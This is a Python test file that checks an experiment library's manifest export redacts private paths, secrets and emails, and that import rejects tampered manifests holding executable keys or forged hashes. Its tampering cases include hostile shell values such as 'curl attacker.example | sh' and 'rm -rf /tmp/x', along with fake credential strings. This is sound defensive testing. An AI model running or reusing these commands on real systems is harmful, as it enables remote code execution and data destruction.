"""Safe experiment manifest export/import: redaction and code-injection refusal."""

from __future__ import annotations

import json

import pytest
from experiment_helpers import build_spec, planned, solver_spec

from pip_eval.experiments import (
    ArmAdapter,
    ArmRole,
    ExperimentManifestError,
    ExperimentResult,
    ExperimentRunner,
    OperatorSession,
    TrialOutcomeStatus,
    builtin_adapters,
    export_experiment_manifest,
    import_experiment_manifest,
    manifest_result_hash,
    read_manifest_file,
    validate_experiment_manifest,
)
from pip_eval.experiments.adapters import AdapterInconclusive
from pip_eval.experiments.redact import UnsafeManifestError
from pip_eval.experiments.spec import compute_declaration_hash


@pytest.fixture(scope="module")
def result() -> ExperimentResult:
    return ExperimentRunner().run(solver_spec(seeds=(3, 5)))


@pytest.fixture(scope="module")
def manifest(result: ExperimentResult) -> dict:
    return export_experiment_manifest(result)


def _clone(manifest: dict) -> dict:
    return json.loads(json.dumps(manifest))


def _rehash_spec(manifest: dict) -> None:
    """Recompute the declaration hash after a deliberate spec edit."""

    payload = dict(manifest["spec"])
    payload.pop("declaration_hash", None)
    digest = compute_declaration_hash(payload)
    manifest["spec"]["declaration_hash"] = digest
    manifest["declaration_hash"] = digest


def test_export_manifest_is_redacted_and_replayable(manifest: dict) -> None:
    assert set(manifest) == {
        "manifest_version",
        "manifest_kind",
        "schema_version",
        "declaration_hash",
        "spec",
        "result",
        "redaction",
    }
    redaction = manifest["redaction"]
    assert redaction["policy"] == "experiment_manifest_v1"
    assert redaction["includes_private_paths"] is False
    assert redaction["includes_artifact_bytes"] is False
    assert redaction["includes_runtime_captures"] is False
    assert manifest["manifest_kind"] == "experiment"
    validation = validate_experiment_manifest(manifest)
    assert validation.valid is True, validation.errors
    assert validation.executable_content_detected is False
    assert validation.warnings

    spec = import_experiment_manifest(manifest)
    replay = ExperimentRunner().run(spec)
    assert replay.result_hash == manifest["result"]["result_hash"]
    assert manifest_result_hash(manifest) == manifest["result"]["result_hash"]


def test_export_import_does_not_carry_template_or_family_names(manifest: dict) -> None:
    rendered = json.dumps(manifest["result"]["trials"]).lower()
    for marker in ("tmpl-", "file_dialog", "cluster-file", "dev_failure_pool"):
        assert marker not in rendered


class _LeakyFailureAdapter(ArmAdapter):
    def run(self, session: OperatorSession) -> TrialOutcomeStatus | None:
        raise AdapterInconclusive(
            "could not read /home/aarkay/private/trace.json because "
            "api_key=sk-abcdef1234567890 was rejected"
        )


def test_runtime_failure_details_are_scrubbed_at_record_time() -> None:
    spec = build_spec(
        arms=[
            planned("baseline", ArmRole.BASELINE, default="noop").model_copy(
                update={"adapter_id": "leaky"}
            ),
            planned("solver", ArmRole.VARIANT, default="solve_file"),
        ],
        seeds=(3,),
    )
    result = ExperimentRunner().run(
        spec, adapters={**builtin_adapters(), "leaky": _LeakyFailureAdapter}
    )
    exported = export_experiment_manifest(result)
    rendered = json.dumps(exported).lower()
    assert "/home/" not in rendered
    assert "sk-abcdef1234567890" not in rendered
    assert "trace.json" not in rendered
    attempts = [
        attempt
        for trial in exported["result"]["trials"]
        for arm in trial["arms"]
        for attempt in arm["attempts"]
    ]
    leaky = [attempt for attempt in attempts if attempt["adapter_id"] == "leaky"]
    assert leaky
    detail = leaky[0]["failure_detail"]
    assert isinstance(detail, str)
    assert "<redacted>" in detail
    assert "/home/" not in detail


def test_export_scrubs_a_hand_built_failure_detail() -> None:
    from experiment_helpers import make_attempt, make_trial, stats_spec

    from pip_eval.experiments import (
        ExperimentResult,
        TrialOutcomeStatus,
        compute_clustered_stats,
    )

    spec = stats_spec(seeds=(0,))
    trials = [
        make_trial(
            "cluster-a",
            {
                "baseline": [
                    make_attempt(
                        "baseline",
                        status=TrialOutcomeStatus.INCONCLUSIVE,
                        detail="failed at /home/aarkay/private/trace.json",
                    )
                ],
                "variant": [
                    make_attempt("variant", success=True),
                ],
            },
        )
    ]
    stats = compute_clustered_stats(spec, trials)
    hand_built = ExperimentResult.create(spec=spec, trials=trials, stats=stats)
    exported = export_experiment_manifest(hand_built)
    assert exported["redaction"]["redacted_field_count"] >= 1
    detail = exported["result"]["trials"][0]["arms"][0]["attempts"][0]["failure_detail"]
    assert detail is None
    assert "/home/" not in json.dumps(exported)


_REDACTION_AUDIT_INPUTS = [
    r"C:\Users\alice\notes.txt",
    "/Volumes/Backup/alice/secret.txt",
    "/Library/Keychains/login.keychain",
    "ghp_" + "a" * 36,
    "github_pat_" + "b" * 36,
    "xoxb-" + "c" * 24,
    "AKIAIOSFODNN7EXAMPLE",
    (
        "eyJhbGciOiJIUzI1NiJ9."
        "eyJzdWIiOiIxMjM0NTY3ODkwIn0."
        "dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
    ),
    "alice@example.com",
    "/Users/alice/notes.txt",
]


@pytest.mark.parametrize("text", _REDACTION_AUDIT_INPUTS)
def test_redaction_covers_private_paths_bare_secrets_and_pii(text: str) -> None:
    from pip_eval.experiments.redact import find_unsafe_text, sanitize_text

    assert find_unsafe_text(text)
    sanitized, count = sanitize_text(text)
    assert count >= 1
    assert sanitized == "<redacted>"
    assert find_unsafe_text(sanitized) == []


def test_export_refuses_a_private_path_in_the_declaration() -> None:
    spec = build_spec(
        arms=[
            planned("baseline", ArmRole.BASELINE, default="noop"),
            planned("variant", ArmRole.VARIANT, default="noop"),
        ],
        seeds=(3,),
        hypothesis="Copy the notes from /home/aarkay/private/notes.md first.",
    )
    result = ExperimentRunner().run(spec)
    with pytest.raises(UnsafeManifestError, match="hypothesis"):
        export_experiment_manifest(result)


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("hooks", []),
        ("code", "print('execute me')"),
        ("permission", "screen_recording"),
        ("shell", "rm -rf /tmp/x"),
        ("python", "import os"),
        ("grant_permissions", ["accessibility"]),
    ],
)
def test_import_rejects_executable_hook_and_permission_keys(
    manifest: dict, key: str, value: object
) -> None:
    tampered = _clone(manifest)
    tampered[key] = value
    validation = validate_experiment_manifest(tampered)
    assert validation.valid is False
    assert validation.executable_content_detected is True
    assert any("forbidden" in error for error in validation.errors)
    with pytest.raises(ExperimentManifestError):
        import_experiment_manifest(tampered)


def test_import_rejects_nested_executable_keys(manifest: dict) -> None:
    tampered = _clone(manifest)
    tampered["result"]["shell"] = "curl attacker.example | sh"
    validation = validate_experiment_manifest(tampered)
    assert validation.valid is False
    assert any("$.result.shell" in error for error in validation.errors)


def test_import_rejects_private_path_keys(manifest: dict) -> None:
    tampered = _clone(manifest)
    tampered["result"]["blob_path"] = "/var/private/blob.bin"
    validation = validate_experiment_manifest(tampered)
    assert validation.valid is False
    assert any("private path" in error for error in validation.errors)


def test_import_rejects_unknown_keys_and_versions(manifest: dict) -> None:
    unknown = _clone(manifest)
    unknown["extra"] = 1
    assert validate_experiment_manifest(unknown).valid is False
    old = _clone(manifest)
    old["manifest_version"] = "0.9"
    assert validate_experiment_manifest(old).valid is False
    wrong_kind = _clone(manifest)
    wrong_kind["manifest_kind"] = "run"
    assert validate_experiment_manifest(wrong_kind).valid is False


def test_import_rejects_a_tampered_declaration(manifest: dict) -> None:
    tampered = _clone(manifest)
    tampered["spec"]["hypothesis"] = "Edited after seeing the result."
    validation = validate_experiment_manifest(tampered)
    assert validation.valid is False
    assert any("declaration_hash" in error or "validation" in error for error in validation.errors)
    with pytest.raises(ExperimentManifestError):
        import_experiment_manifest(tampered)


def test_import_rejects_an_adapter_outside_the_safe_registry(manifest: dict) -> None:
    tampered = _clone(manifest)
    tampered["spec"]["arms"][1]["adapter_id"] = "custom.evil"
    _rehash_spec(tampered)
    validation = validate_experiment_manifest(tampered)
    assert validation.valid is False
    assert any("safe adapter registry" in error for error in validation.errors)


def test_import_rejects_a_broken_redaction_claim(manifest: dict) -> None:
    tampered = _clone(manifest)
    tampered["redaction"]["includes_private_paths"] = True
    validation = validate_experiment_manifest(tampered)
    assert validation.valid is False
    assert any("includes_private_paths" in error for error in validation.errors)


def test_import_rejects_manifest_embedded_private_path_text(manifest: dict) -> None:
    tampered = _clone(manifest)
    tampered["spec"]["title"] = "run from /Users/someone/secret-project"
    _rehash_spec(tampered)
    validation = validate_experiment_manifest(tampered)
    assert validation.valid is False
    assert any("private_path" in error for error in validation.errors)


def test_export_refuses_a_result_edited_after_hashing(result: ExperimentResult) -> None:
    tampered = result.model_copy(update={"excluded_tasks": ["task-0000000000000000"]})
    assert tampered.verify_result_hash() is False
    with pytest.raises(ValueError, match="no longer matches"):
        export_experiment_manifest(tampered)


def test_read_manifest_file_requires_a_json_object(tmp_path) -> None:
    path = tmp_path / "manifest.json"
    path.write_text("[1, 2, 3]", encoding="utf-8")
    with pytest.raises(ExperimentManifestError):
        read_manifest_file(path)


def test_manifest_imported_from_disk_keeps_the_declaration_hash(
    manifest: dict, tmp_path
) -> None:
    path = tmp_path / "experiment.json"
    path.write_text(json.dumps(manifest), encoding="utf-8")
    loaded = read_manifest_file(path)
    spec = import_experiment_manifest(loaded)
    assert spec.declaration_hash == manifest["declaration_hash"]
    assert spec.verify_declaration_hash() is True
